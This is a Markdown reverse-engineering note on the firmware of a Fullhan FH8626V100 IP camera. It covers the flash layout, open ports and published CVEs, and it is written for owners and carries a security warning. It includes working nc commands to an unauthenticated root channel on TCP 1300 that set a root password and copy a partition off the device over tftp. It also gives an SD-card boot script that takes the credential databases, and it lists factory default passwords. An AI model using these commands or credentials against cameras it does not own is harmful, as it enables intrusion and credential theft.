# Firmware notes (YGT AJL33PQ0866 / Fullhan FH8626V100)

Reverse-engineering notes for the camera itself (the Linux system inside it), separate from
the [network protocol](../decode/PROTOCOL.md) the Home Assistant integration speaks.

Everything here was found on my own camera: model `AJL33PQ0866`, firmware
`YGT.AJL33PQ0866-v230511.1400` (kernel built 2022‑08‑04, app partition 2023‑05‑11).

> ⚠️ **Security warning.** This camera ships an **unauthenticated root command channel on
> TCP 1300** (see below). Anyone on the same network can run commands on it as root, with no
> password. Keep these cameras on an isolated VLAN with no internet access. This is the public
> vulnerability **CVE‑2026‑51402**.

## Hardware / OS

| | |
|---|---|
| SoC | Fullhan **FH8626V100** (ARMv6/v7, single core) |
| Kernel | Linux **4.9.129**, built `zt@fullhan` 2022‑08‑04 |
| libc | uClibc (gcc 6.5.0) |
| RootFS | SquashFS (xz), read‑only, on `/app` |
| Writable | JFFS2 on `/app/userdata` (config) and `/app/res` (resources) |
| Userland | BusyBox v1.26.2 (ash) |
| Sensors | GC1054 / JXF37 MIPI (per model) |
| Main app | `/app/abin/apollo` (RTSP server, device logic, boot sound) |

## Flash layout (`/proc/mtd`)

```
mtd0  0x010000  bootstrap
mtd1  0x010000  uboot-env
mtd2  0x030000  uboot
mtd3  0x300000  kernel        (uImage, Linux 4.9.129)
mtd4  0x080000  data          (JFFS2, rw)  -> /app/userdata
mtd5  0x080000  res           (JFFS2, rw)  -> /app/res
mtd6  0x3b0000  app           (SquashFS, ro) -> /app
```

Kernel command line: `console=ttyS0,115200 mem=39M mtdparts=spi_flash:...`. So there is also a
**serial/UART console** on `ttyS0` @ 115200 for anyone who prefers the hardware route.

## Open ports (observed on my unit, on the LAN)

All ports below are vendor ones (`apollo`/`noodles`). Tested = seen on the wire; static = from the binary only.

| Port | Service | Notes |
|------|---------|-------|
| 23/tcp | BusyBox telnetd | root login; password unknown, common defaults fail (CVE‑2026‑51405) |
| 843/tcp | `noodles` | Flash socket policy; also answered `<SYSTEM>`‑style probes; not characterised |
| 1300/tcp | `noodles` `<SYSTEM>` channel | **unauthenticated command execution** (CVE‑2026‑51402) |
| 6688/tcp | ONVIF + HTTP | ONVIF SOAP (`/onvif/*`) **and** JPEG snapshot (`/snapshot/PROFILE_000`); same admin login (CVE‑2026‑51404) |
| 8554/tcp | RTSP | `rtsp://admin:admin123456@IP:8554/profile0` (main) / `profile1` / `profile2`; resolutions: [MANUAL §3.2](../decode/MANUAL.md#32-camera-image-osd-videoaudio-encoding) |
| 8699/tcp | `apollo` P2P | rendezvous / hole‑punch for the ZJ cloud; replies `FAIL` to a bad ZJ frame (framing‑gated). Port is computed at run time, so it may differ on other builds. No pre‑login read/reconfig found (handler in the stripped SDK). Tested on the wire; bind static‑partial |
| 9876/tcp | `apollo` "YG" quick‑config | **`get_net`/`set_net` with no login** (see §7.3 below). `get_net` tested (dumps the full net config, read‑only); `set_net` static |
| 16668/tcp | vendor control | the local protocol the integration uses (needs the owner token) |
| 3702/udp | ONVIF WS‑Discovery | `apollo`; no auth. Tested |
| 5012/udp | `noodles` "YG" discovery | multicast 224.0.0.111; plaintext reply with serial / CID / MAC / model / firmware — **info leak, no login** |
| 8000, 8002/udp | `apollo` media | RTP; listen on `0.0.0.0`, reachable on the LAN (not cloud‑outbound), fixed ports. Static‑partial |
| 16658/udp | `apollo` "YG" quick‑config (Tras‑framed) | same `get_net`/`set_net` as 9876, behind the obfuscated Tras framing. Static only |
| 19966/udp | `apollo` "YG" quick‑config | same `get_net`/`set_net` as 9876, **no login**. `get_net` tested |

The "YG" quick‑config service (9876/tcp, 19966/udp, 16658/udp) is a second unauthenticated path besides 1300: a
16‑byte header + a JSON `{"cmd":...}`, with no token, password or signature anywhere from parse to handler. Each
field must be a JSON boolean (`"ip":true`); a number or string is silently dropped, which is why an early test saw
only the MAC. With booleans it does two things, both with no login: `get_net` dumps the full network config (IP,
netmask, gateway, DNS, DHCP, interface, MAC) in one request, an unauthenticated config leak (confirmed live on 19966,
read‑only); `set_net` (`fcn.001fe0a0`) reconfigures that same network (SADP‑class): it writes `ifcfg` files
(`/mnt/sd/wifi/ifcfg.wlan0`, `/app/userdata/ifcfg.*`). No login is needed to reach it; only the write itself is
untested, and it persists, so a reboot re‑applies it. Neither reaches root, so 1300 is
still the worst finding, but both are reasons to keep this camera on a trusted network. Details: [MANUAL §7.3](../decode/MANUAL.md#73-debug--engineering--backdoor-paths-code).

In the vendor's AP‑setup mode only 8554 is reported open; the command ports above are reachable
once the camera is on your normal Wi‑Fi. Getting it onto Wi‑Fi **without the vendor app** (e.g. the
app is dead) is possible via a QR code the camera films or an SD‑card config file — see
[`PROVISIONING.md`](PROVISIONING.md).

## Credentials (and how to extract them)

Three sets of credentials matter:

- **OwnerToken** — the 32‑char token the Home Assistant integration (and the vendor app) use to
  log in on port 16668. It is stored on the camera in
  `/app/userdata/ZJCONF/config/groupcfg.db` under the key `OwnerToken`.
- **RTSP / ONVIF users** — stored (obfuscated) in `/app/userdata/ipc.db`. They are NOT computed
  in the firmware; they are plain DB rows, so they are the same on every unit of a model unless
  changed. On this model (AJL33PQ0866):
  - `admin` / `admin123456` — normal user
  - `super` / `anjiasuper` — **factory super‑user** (full access; same on all units of the model —
    a security weakness, not something you set). Both work on RTSP and ONVIF. *(Live‑tested.)*

The obfuscation in `ipc.db` is `base64( bitwise‑NOT("key=value") )`, one record per line, after a
16‑byte header, with a 1‑byte length prefix on each decoded record.

### `tools/extract_credentials.py`

[`../tools/extract_credentials.py`](../tools/extract_credentials.py) pulls all of the above off a
camera **you own**, over the LAN, with no app and no prior token. It uses the port‑1300 backdoor
to set a root password (saved in `/app/userdata/shadow`, so it survives reboots), reads the token,
and pulls `ipc.db` over TFTP to decode the users:

```sh
python3 tools/extract_credentials.py <camera-ip>
```

This is handy for first‑time setup of the integration: it is the easiest way to get the owner
token without the phone app.

## ONVIF — a standard protocol, enabled by default

The camera speaks **ONVIF on port 6688 out of the box** (no setting to turn on), authenticated
with the same `admin` / `admin123456`. Live probe of this unit returned:

- Device, **Media**, **Events**, **PTZ** and **Imaging** services all present.
- 3 media profiles → `rtsp://IP:8554/profile0` (main, H264), `profile1` and `profile2` (resolutions:
  [MANUAL §3.2](../decode/MANUAL.md#32-camera-image-osd-videoaudio-encoding)).
- Snapshot: `http://IP:6688/snapshot/PROFILE_000`.
- **Events**: a PullPoint subscription delivers **local motion events** with no
  cloud (rule `YGMotionDetectorRule`, `IsMotion` `true`/`false`) — verified live
  (moving the camera on PTZ flips it within ~1 s). This is what Home Assistant's
  built‑in ONVIF integration turns into a motion `binary_sensor`. The vendor's
  own app instead gets motion alarms via the cloud push server, which is why the
  cloud‑free *custom* integration has no motion entity of its own.

So the camera can be used by any ONVIF client (Home Assistant's ONVIF integration, Frigate, a
standalone NVR, …) — including **PTZ over standard ONVIF** — without this custom integration.
The custom integration still adds the vendor‑only extras (the wide↔tele lens switch, which ONVIF
can't do, plus presets, OSD, motion toggle, speaker, sounds, clock sync).

## The port‑1300 command channel (how to get in, no password)

The service on TCP 1300 runs the body of a `<SYSTEM>…</SYSTEM>` message in a shell as **root**
and replies `<SYSTEM_ACK>ok</SYSTEM_ACK>`. It does not return the command's output (blind).

```sh
printf '<SYSTEM>id</SYSTEM>' | nc <IP> 1300      # -> <SYSTEM_ACK>ok</SYSTEM_ACK>
```

Because it is blind, there are two easy ways to actually use it:

**A. Get an interactive shell.** Set a root password, then telnet in (port 23 is
already open). The camera saves the new password in `/app/userdata/shadow`, so it **stays after a
reboot** (anyone on the network can set it again the same way):

```sh
printf '<SYSTEM>echo "root:TEMPPASS" | chpasswd</SYSTEM>' | nc <IP> 1300
telnet <IP>        # login: root / TEMPPASS
```

**B. Push files out with the camera's own `wget`/`tftp`** (the box has no `nc` outbound, but
`wget` and a `tftp` client work). This is how I dumped the firmware without writing anything:

```sh
# on a laptop: run a TFTP server (see original/README.md). Then, via port 1300:
printf '<SYSTEM>cd /tmp; tftp -p -b 1400 -l /dev/mtdblock6 -r app.bin <LAPTOP> 6969 &</SYSTEM>' | nc <IP> 1300
```

## Root via SD card (no network)

`app_init.sh` runs this at every boot, as **root**, before the app starts:

```sh
# sd upgrade
if [ -d /mnt/sd/upgrade ] ; then
    if [ -f /mnt/sd/upgrade/iu.sh ] ; then
        cp /mnt/sd/upgrade/iu.sh /home/
    fi
    if [ -f /home/iu.sh ] ; then
        chmod +x /home/iu.sh
        /home/iu.sh -s          # <-- your script, as root
    fi
    rm -f /home/iu.sh
fi
```

So a file at **`/mnt/sd/upgrade/iu.sh`** on a FAT microSD runs **as root at boot**, with no
network and no password. This is the offline alternative to the port‑1300 channel, which
needs the camera already on a LAN — in the vendor's AP‑setup mode only 8554 is open, so port
1300 isn't reachable there. The SD hook works even on a camera that was never set up (dead app).

Example `iu.sh` — set a known root password and copy the credential DBs onto the card:

```sh
#!/bin/sh
echo "root:TEMPPASS" | chpasswd
cp /app/userdata/ipc.db /mnt/sd/                          # RTSP / ONVIF users
cp /app/userdata/ZJCONF/config/groupcfg.db /mnt/sd/       # owner token
```

Power on, remove the card, and decode the `.db` files on a PC (same obfuscation as the
"Credentials" section above). The script re‑runs every boot while the card is in, so remove
it when done.

**Tested on my unit** (2026-12-11): the hook runs at about 7.7 s of uptime, before `apollo`, so before
the watchdog starts. I use it to flash the add-ons' boot hook: see `../addons/start-mods-at-boot/README.md`. Prior art: the `pingumacpenguin/FH86XX_Cameras` project documents the same `iu.sh`
SD hook on related FH86xx cameras.

## Voice prompts ("welcome to use", "okay")

The prompts are WAV files in `/app/res/wav` (writable JFFS2), named in `apollo`'s code, played at full
level whatever the speaker volume; the app has no setting to turn them off. Power-on plays `welcome.wav`
("welcome to use"), and `wifi_on.wav` ("okay") follows when the WiFi connects. An older version of
this section said the "OK" was `op0.wav`: wrong, `op0.wav` is a tone for a QR code read.

The `better-voice-prompts` add-on replaces them with a clearer voice and turns the tones into spoken
prompts; with `speaker-volume-works`, speaker volume 0 silences every sound, power-on prompts included
(there is no separate on/off switch). See
[`../addons/better-voice-prompts/README.md`](../addons/better-voice-prompts/README.md), which also
lists when each one plays. The stock files are in `original/mtd5_res.bin`.

## RTSP password

`admin` / `admin123456` on port 8554 for this model. It is **not** stored as plain text in the
flash — it is computed/checked inside the `apollo` binary, and differs per model. So there is no
config file to read it from; recovering it on a model where `admin123456` fails means reversing
`apollo` or using the PSIA endpoint below.

## Related public research / CVEs (2026)

Same SoC/firmware family (tested by others on model AJL30PG0803, fw v201222.1007):

- **CVE‑2026‑51402** – unauthenticated OS command injection via the `<SYSTEM>` protocol on
  TCP 1300 (what I used above).
- **CVE‑2026‑51403 / 51406** – unauthenticated PSIA API (`/PSIA/*`); `GET
  /PSIA/Security/AAA/users` reportedly returns admin credentials in plain text.
- **CVE‑2026‑51404** – unauthenticated JPEG snapshot on TCP 6688.
- **CVE‑2026‑51405** – BusyBox telnetd enabled by default.
- **CVE‑2026‑51407** – Wi‑Fi SSID/PSK stored in plain text in `/app/userdata/ifcfg.wlan0`.

Prior art for this chip family: the `pingumacpenguin/FH86XX_Cameras` project documents the same
port‑1300 `<SYSTEM>` channel and an SD‑card `iu.sh` hook on FH8616 units.

## The dumps

The seven raw partitions are in [`original/`](original/), published after redacting my own
data: the Wi‑Fi SSID/PSK (`mtd4`) and the per‑device UID `CTEI` (`mtd1`, `mtd3`) are blanked.
The vendor binaries and the camera's self‑signed TLS key (`mtd6`) are left in. See
[`original/README.md`](original/README.md) for the file list, checksums, redactions and how to
extract them.
